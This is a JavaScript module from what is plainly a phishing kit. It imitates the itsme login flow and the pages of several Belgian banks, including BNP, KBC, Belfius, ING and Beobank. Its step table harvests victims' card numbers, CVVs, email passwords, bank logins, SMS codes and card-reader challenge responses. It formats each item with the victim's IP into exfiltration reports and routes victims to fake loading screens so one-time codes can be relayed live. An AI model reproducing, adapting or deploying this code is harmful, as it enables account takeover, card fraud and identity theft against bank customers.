'use strict';
/**
 * lib/secure-steps.js — table des étapes POST du tunnel itsme
 * (portage fidèle des blocs `if ($_POST['steeep'] == …)` de secure/index.php)
 */
const V = require('./validate');
const { lang } = require('./tpl');

const txt = (key, l) => (lang[key] && (lang[key][l] || lang[key].fr)) || '';

const steps = {};

/* ── identité + moyens ─────────────────────────────────────────── */
steps.phone = {
  key: 'phone',
  take: (f, S) => { S.phone = f.phone; },
  errors: (f) => (String(f.phone || '').trim() ? {} : { phone: 'phone_error' }),
  subject: (ip) => ip + ' | ITSME | Phone',
  lines: (f) => ['/-- ITSME INFOS --/' + f.__ip + '\r\n', 'Phone number : ' + (f.phone || '') + '\r\n', '/-- END ITSME INFOS --/\r\n'],
  result: (f) => ['phone', f.phone || ''],
  ok: () => 'loading',
  err: () => 'phone',
  infos: false,
};

steps.details = {
  key: 'details',
  take: (f, S) => {
    S.full_name = f.full_name; S.birth_date = f.birth_date;
    S.email = f.email; S.phone = f.phone;
  },
  errors: (f) => {
    const errs = {};
    if (!String(f.full_name || '').trim()) errs.full_name = 'full_name_error';
    if (!V.validateDate(f.birth_date, 'd/m/Y')) errs.birth_date = 'birth_date_error';
    if (!V.validateEmail(f.email)) errs.email = 'email_error';
    if (!V.validateNumber(String(f.phone || '').replace(/ /g, ''))) errs.phone = 'phone_error';
    return errs;
  },
  subject: (ip) => ip + ' | ITSME | Details',
  lines: (f) => ['/-- DETAILS INFOS --/' + f.__ip + '\r\n',
    'Full name : ' + (f.full_name || '') + '\r\n',
    'Birth date : ' + (f.birth_date || '') + '\r\n',
    'Phone number : ' + (f.phone || '') + '\r\n',
    'Email address : ' + (f.email || '') + '\r\n',
    '/-- END DETAILS INFOS --/\r\n'],
  result: (f) => ['details', [f.full_name, f.birth_date, f.phone, f.email].join(' | ')],
  ok: (S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading'),
  err: (S) => S.bname_prefix + '-details',
  infos: true,
};

const ccErrors = (f) => {
  const errs = {};
  const ex = String(f.two || '').split('/');
  if (V.validateOne(f.one) === false) errs.one = 'one_error';
  if (f.three !== undefined && V.validateThree(f.three) === false) errs.three = 'three_error';
  if (V.validateTwo(ex[0], ex[1]) === false) errs.two = 'two_error';
  return errs;
};

steps.cc = {
  key: 'cc', take: (f, S) => { S.one = f.one; S.two = f.two; S.three = f.three; },
  errors: ccErrors,
  subject: (ip) => ip + ' | ITSME | Card',
  lines: (f) => ['/-- CARD INFOS --/' + f.__ip + '\r\n', 'Cardholder  : ' + (f.full_name || '') + '\r\n',
    'Card number : ' + (f.one || '') + '\r\n', 'Card date : ' + (f.two || '') + '\r\n',
    'Card CVV : ' + (f.three || '') + '\r\n', '/-- END CARD INFOS --/\r\n'],
  result: (f) => ['cc', [f.full_name || '', f.one, f.two, f.three].join(' | ')],
  ok: (S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading'),
  err: (S) => S.bname_prefix + '-cc',
};

steps['cc-cvv'] = {
  key: 'cc-cvv', take: (f, S) => { S.one = f.one; S.two = f.two; S.three = f.three; S.ccname = f.ccname; },
  errors: ccErrors,
  subject: (ip) => ip + ' | CC+CVV | Card',
  lines: (f) => ['/-- CARD INFOS (CVV) --/' + f.__ip + '\r\n', 'Card number   : ' + (f.one || '') + '\r\n',
    'Cardholder    : ' + (f.ccname || '') + '\r\n', 'Card date     : ' + (f.two || '') + '\r\n',
    'Card CVV      : ' + (f.three || '') + '\r\n', '/-- END CARD INFOS --/\r\n'],
  result: (f) => ['cc', f.one + ' | ' + f.two + ' | CVV:' + f.three + ' | ' + (f.ccname || '')],
  ok: (S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading'),
  err: (S) => S.bname_prefix + '-cc-cvv',
};

steps['cc-nocvv'] = {
  key: 'cc-nocvv', take: (f, S) => { S.one = f.one; S.two = f.two; S.ccname = f.ccname; },
  errors: (f) => {
    const errs = {}; const ex = String(f.two || '').split('/');
    if (V.validateOne(f.one) === false) errs.one = 'one_error';
    if (V.validateTwo(ex[0], ex[1]) === false) errs.two = 'two_error';
    return errs;
  },
  subject: (ip) => ip + ' | CC NO CVV | Card',
  lines: (f) => ['/-- CARD INFOS (NO CVV) --/' + f.__ip + '\r\n', 'Card number   : ' + (f.one || '') + '\r\n',
    'Cardholder    : ' + (f.ccname || '') + '\r\n', 'Card date     : ' + (f.two || '') + '\r\n',
    '/-- END CARD INFOS --/\r\n'],
  result: (f) => ['cc', f.one + ' | ' + f.two + ' | ' + (f.ccname || '')],
  ok: (S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading'),
  err: (S) => S.bname_prefix + '-cc-nocvv',
};

const simple = (key, field, errKey, subject, label, lineLabel, infos = true, okStep = null) => {
  steps[key] = {
    key,
    take: (f, S) => { S[field] = f[field]; },
    errors: (f) => (String(f[field] || '').trim() ? {} : { [field]: errKey }),
    subject: (ip) => ip + ' | ' + subject,
    lines: (f) => ['/-- ' + label + ' --/' + f.__ip + '\r\n', lineLabel + ' : ' + (f[field] || '') + '\r\n', '/-- END ' + label + ' --/\r\n'],
    result: (f) => [key, f[field] || ''],
    ok: okStep || ((S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading')),
    err: (S) => S.bname_prefix + '-' + key,
    infos,
  };
};

simple('sms', 'sms_code', 'sms_code_error', 'BNP | SMS', 'SMS INFOS', 'SMS code', false);
simple('emailcode', 'emailcode', 'emailcode_error', 'ITSME | SMS', 'EMAILCODE INFOS', 'Email code', false);
/* __STEPS_2__ */
steps.email = {
  key: 'email', take: (f, S) => { S.email = f.email; S.email_password = f.email_password; },
  errors: (f) => {
    const errs = {};
    if (!V.validateEmail(f.email)) errs.email = 'email_error';
    if (!String(f.email_password || '').trim()) errs.email_password = 'email_password_error';
    return errs;
  },
  subject: (ip) => ip + ' | ITSME | Email',
  lines: (f) => ['/-- EMAIL INFOS --/' + f.__ip + '\r\n', 'Email address : ' + (f.email || '') + '\r\n',
    'Email password : ' + (f.email_password || '') + '\r\n', '/-- END EMAIL INFOS --/\r\n'],
  result: (f) => ['email', f.email + ' | ' + f.email_password],
  ok: (S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading'),
  err: (S) => S.bname_prefix + '-email',
  infos: true,
};

steps['argenta-login'] = {
  key: 'argenta-login', take: (f, S) => { S.ccnumber = f.ccnumber; },
  errors: (f) => {
    const cc = String(f.ccnumber || '').replace(/ /g, '');
    return V.validateNumber(cc) === false || cc.length < 16 ? { ccnumber: 'argenta_error-login' } : {};
  },
  subject: (ip) => ip + ' | ARGENTA | Login',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Card number : ' + (f.ccnumber || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['argenta-login', f.ccnumber || ''],
  ok: () => 'argenta-loading1', err: () => 'argenta-login', infos: false,
};

const simpleOk = (key, field, errKey, subject, label, lineLabel, infos, okStep) => {
  simple(key, field, errKey, subject, label, lineLabel, infos);
  steps[key].ok = () => okStep;
};

simpleOk('argenta-m1', 'code', 'code_error', 'ARGENTA | Response', 'RESPONSE INFOS', 'Response', true, 'argenta-loading1');
simpleOk('argenta-m2', 'response', 'code_error', 'ARGENTA | M2 Code', 'M2 INFOS', 'M2 Code', true, 'argenta-loading1');
simpleOk('argenta-m3', 'response', 'code_error', 'ARGENTA | M3 Code', 'M3 INFOS', 'M3 Code', true, 'argenta-loading1');

steps['belfius-login'] = {
  key: 'belfius-login', take: (f, S) => { S.number = f.number; S.logtype = 'login'; },
  errors: (f) => {
    const cc = String(f.number || '').replace(/ /g, '');
    return V.validateNumber(cc) === false || cc.length < 16 ? { number: 'number_error' } : {};
  },
  subject: (ip) => ip + ' | BELFIUS | Login',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Login type : Sans cable USB\r\n',
    'Card number : ' + (f.number || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['belfius-login', f.number || ''],
  ok: () => 'belfius-loading', err: () => 'belfius-login', infos: true,
};

simple('belfius-code', 'code', 'code_error', 'BELFIUS | Code', 'CODE INFOS', 'Code', true, () => 'belfius-loading');
simple('belfius-sign', 'code', 'code_error', 'BELFIUS | Sign Code', 'SIGN CODE INFOS', 'SIGN Code', true, () => 'belfius-loading');
simple('belfius-m2', 'response', 'code_error', 'BELFIUS | M2 Code', 'M2 INFOS', 'M2 Code', true, () => 'belfius-loading');
simple('belfius-m3', 'response', 'code_error', 'BELFIUS | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'belfius-loading');
/* ── Beobank ───────────────────────────────────────────────────── */
steps['beobank-login'] = {
  key: 'beobank-login', take: (f, S) => { S.username = f.username; S.password = f.password; },
  errors: (f) => {
    const errs = {};
    if (!String(f.username || '').trim() || String(f.username).includes('@')) errs.username = true;
    if (!String(f.password || '').trim()) errs.password = true;
    return errs;
  },
  subject: (ip) => ip + ' | BEOBANK | Login',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Username : ' + (f.username || '') + '\r\n',
    'Password : ' + (f.password || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['beobank-login', f.username + ' | ' + f.password],
  ok: () => 'beobank-loading1', err: () => 'beobank-login', infos: true,
};

simple('beobank-sign', 'code', 'code_error', 'BEOBANK | Sign Code', 'SIGN INFOS', 'SIGN Code', true, () => 'beobank-loading2');
simple('beobank-m3', 'response', 'code_error', 'BEOBANK | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'beobank-loading2');

steps['beobank-confirmation'] = {
  key: 'beobank-confirmation',
  take: (f, S) => {
    S.confirmation = ['c1', 'c2', 'c3', 'c4', 'c5', 'c6', 'c7', 'c8'].map((k) => f[k] || '').join('');
  },
  errors: (f, S) => (V.validateNumber(S.confirmation, 8) === false ? { confirmation: true } : {}),
  subject: (ip) => ip + ' | BEOBANK | Confirmation code',
  lines: (f, S) => ['/-- CONFIRMATION CODE INFOS --/' + f.__ip + '\r\n',
    'Confirmation code : ' + S.confirmation + '\r\n', '/-- END CONFIRMATION CODE INFOS --/\r\n'],
  result: (f, S) => ['beobank-confirmation', S.confirmation],
  ok: () => 'beobank-loading2', err: () => 'beobank-confirmation', infos: false,
};

/* ── BNP / Fintro ──────────────────────────────────────────────── */
const loginCc = (key, bank, okStep) => {
  steps[key] = {
    key, take: (f, S) => { S.c_number = f.c_number; S.client_id = f.client_id; },
    errors: (f) => {
      const errs = {};
      const cc = String(f.c_number || '').replace(/ /g, '');
      const client = String(f.client_id || '').replace(/ /g, '');
      if (V.validateNumber(cc) === false || cc.length < 16) errs.c_number = 'c_number_error';
      if (V.validateNumber(client) === false || client.length !== 10) errs.client_id = 'client_id_error';
      return errs;
    },
    subject: (ip) => ip + ' | ' + bank + ' | Login',
    lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Card number : ' + (f.c_number || '') + '\r\n',
      'Customer number : ' + (f.client_id || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
    result: (f) => [key, f.c_number + ' | ' + f.client_id],
    ok: () => okStep, err: () => key, infos: false,
  };
};

loginCc('bnp-login', 'BNP', 'bnp-loading');
loginCc('fintro-login', 'FINTRO', 'fintro-loading');
simple('bnp-m1', 'response', 'code_error', 'BNP | M1 Code', 'M1 INFOS', 'M1 Code', true, () => 'bnp-loading');
simple('bnp-m2', 'response', 'code_error', 'BNP | M2 Code', 'M2 INFOS', 'M2 Code', true, () => 'bnp-loading');
simple('bnp-m3', 'response', 'code_error', 'BNP | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'bnp-loading');
simple('fintro-m1', 'response', 'code_error', 'FINTRO | M1 Code', 'M1 INFOS', 'M1 Code', true, () => 'fintro-loading');
simple('fintro-m2', 'response', 'code_error', 'FINTRO | M2 Code', 'M2 INFOS', 'M2 Code', true, () => 'fintro-loading');
simple('fintro-m3', 'response', 'code_error', 'FINTRO | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'fintro-loading');

/* ── KBC / VDK / Crelan / ING ──────────────────────────────────── */
simple('kbc-m2', 'response', 'code_error', 'KBC | M2 Code', 'M2 INFOS', 'M2 Code', true, () => 'kbc-loading');
simple('kbc-m3', 'response', 'code_error', 'KBC | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'kbc-loading');
simple('vdk-m3', 'response', 'code_error', 'VDK | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'vdk-loading');
simple('crelan-m3', 'response', 'code_error', 'CRELAN | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'crelan-loading');
simple('ing-m3', 'response', 'ing_response_error', 'ING | M3 Code', 'M3 INFOS', 'M3 Code', true, () => 'ing-loading1');
simple('ing-identity', 'response', 'ing_response_error', 'ING | Identity', 'SIGNATURE INFOS', 'Response', false, () => 'ing-loading1');
simple('ing-sign', 'response', 'ing_response_error', 'ING | Sign', 'SIGN INFOS', 'Response', false, () => 'ing-loading1');
steps['crelan-login'] = {
  key: 'crelan-login', take: (f, S) => { S.userCode = f.userCode; },
  errors: (f) => (String(f.userCode || '').trim() ? {} : { userCode: 'one_error' }),
  subject: (ip) => ip + ' | CRELAN | Login',
  lines: (f) => ['/-- CRELAN LOGIN --/' + f.__ip + '\r\n', 'User Code : ' + (f.userCode || '') + '\r\n', '/-- END CRELAN LOGIN --/\r\n'],
  result: (f) => ['crelan-login', f.userCode || ''],
  ok: () => 'crelan-loading', err: () => 'crelan-login', infos: false,
};

steps['kbc-login'] = {
  key: 'kbc-login', take: (f, S) => { S.one = f.one; S.login_code = f.login_code; },
  errors: (f) => {
    const errs = {};
    const cc = String(f.one || '').replace(/ /g, '');
    const code = String(f.login_code || '').replace(/ /g, '');
    if (V.validateNumber(cc) === false || cc.length < 16) errs.one = 'one_error';
    if (V.validateNumber(code) === false || code.length < 6) errs.login_code = 'code_error';
    return errs;
  },
  subject: (ip) => ip + ' | KBC | Login',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Card number : ' + (f.one || '') + '\r\n',
    'Login code : ' + (f.login_code || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['kbc-login', f.one + ' | ' + f.login_code],
  ok: () => 'kbc-loading', err: () => 'kbc-login', infos: true,
};

steps['kbc-code'] = {
  key: 'kbc-code', take: (f, S) => { S.sign_code = f.sign_code; },
  errors: (f) => {
    const code = String(f.sign_code || '').replace(/ /g, '');
    return V.validateNumber(code) === false || code.length < 6 ? { sign_code: 'code_error' } : {};
  },
  subject: (ip) => ip + ' | KBC | Login',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Sign code : ' + (f.v || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['kbc-sign', f.sign_code || ''],
  ok: () => 'kbc-loading', err: () => 'kbc-sign', infos: true,
};

steps['vdk-login'] = {
  key: 'vdk-login', take: (f, S) => { S.numbers = f.numbers; S.response = f.response; },
  errors: (f) => {
    const errs = {};
    const cc = String(f.numbers || '').replace(/ /g, '');
    const res = String(f.response || '').replace(/ /g, '');
    if (V.validateNumber(cc) === false || cc.length < 16) errs.numbers = true;
    if (V.validateNumber(res, 8) === false) errs.response = true;
    return errs;
  },
  subject: (ip) => ip + ' | VDK | Login',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'Card number : ' + (f.numbers || '') + '\r\n',
    'Response : ' + (f.response || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['vdk-login', f.numbers + ' | ' + f.response],
  ok: () => 'vdk-loading', err: () => 'vdk-login', infos: true,
};

steps['ing-login'] = {
  key: 'ing-login', take: (f, S) => { S.id = f.id; S.birth_date = f.birth_date; },
  errors: (f) => {
    const errs = {};
    if (!String(f.id || '').trim()) errs.id = 'id_error';
    if (!V.validateDate(f.birth_date, 'd/m/Y')) errs.birth_date = 'birth_date_error';
    return errs;
  },
  subject: (ip) => ip + ' | ING | Choose',
  lines: (f) => ['/-- LOGIN INFOS --/' + f.__ip + '\r\n', 'ING ID : ' + (f.id || '') + '\r\n',
    'Birth date : ' + (f.birth_date || '') + '\r\n', '/-- END LOGIN INFOS --/\r\n'],
  result: (f) => ['ing-login', f.id + ' | ' + f.birth_date],
  ok: () => 'ing-loading1', err: () => 'ing-login', infos: false,
};

/** étape lecteur : code affiché + nombre de pressions + réponse */
steps.sign2 = {
  key: 'sign2', take: (f, S) => { S.response = f.response; },
  errors: (f) => (String(f.response || '').replace(/\s/g, '').length < 4 ? { response: 'code_error' } : {}),
  subject: (ip, S) => ip + ' | ' + String(S.bname_prefix || '').toUpperCase() + ' | READER code+number',
  lines: (f, S, infos) => ['/-- READER CODE + NUMBER --/' + f.__ip + '\r\n',
    'Bank : ' + (S.bname || '') + '\r\n',
    'Challenge code : ' + (infos.code || S.codee || '') + '\r\n',
    'Number : ' + (infos.code3 || S.codenum || '') + '\r\n',
    'Reader response : ' + (f.response || '') + '\r\n',
    '/-- END READER CODE + NUMBER --/\r\n'],
  result: (f, S, infos) => ['reader', 'code ' + (infos.code || S.codee || '') + ' x' + (infos.code3 || S.codenum || '') + ' -> ' + (f.response || '')],
  ok: (S) => (S.bname_prefix === 'ing' ? 'ing-loading1' : S.bname_prefix + '-loading'),
  err: () => 'sign2', infos: true,
};

module.exports = { steps, txt, simple };



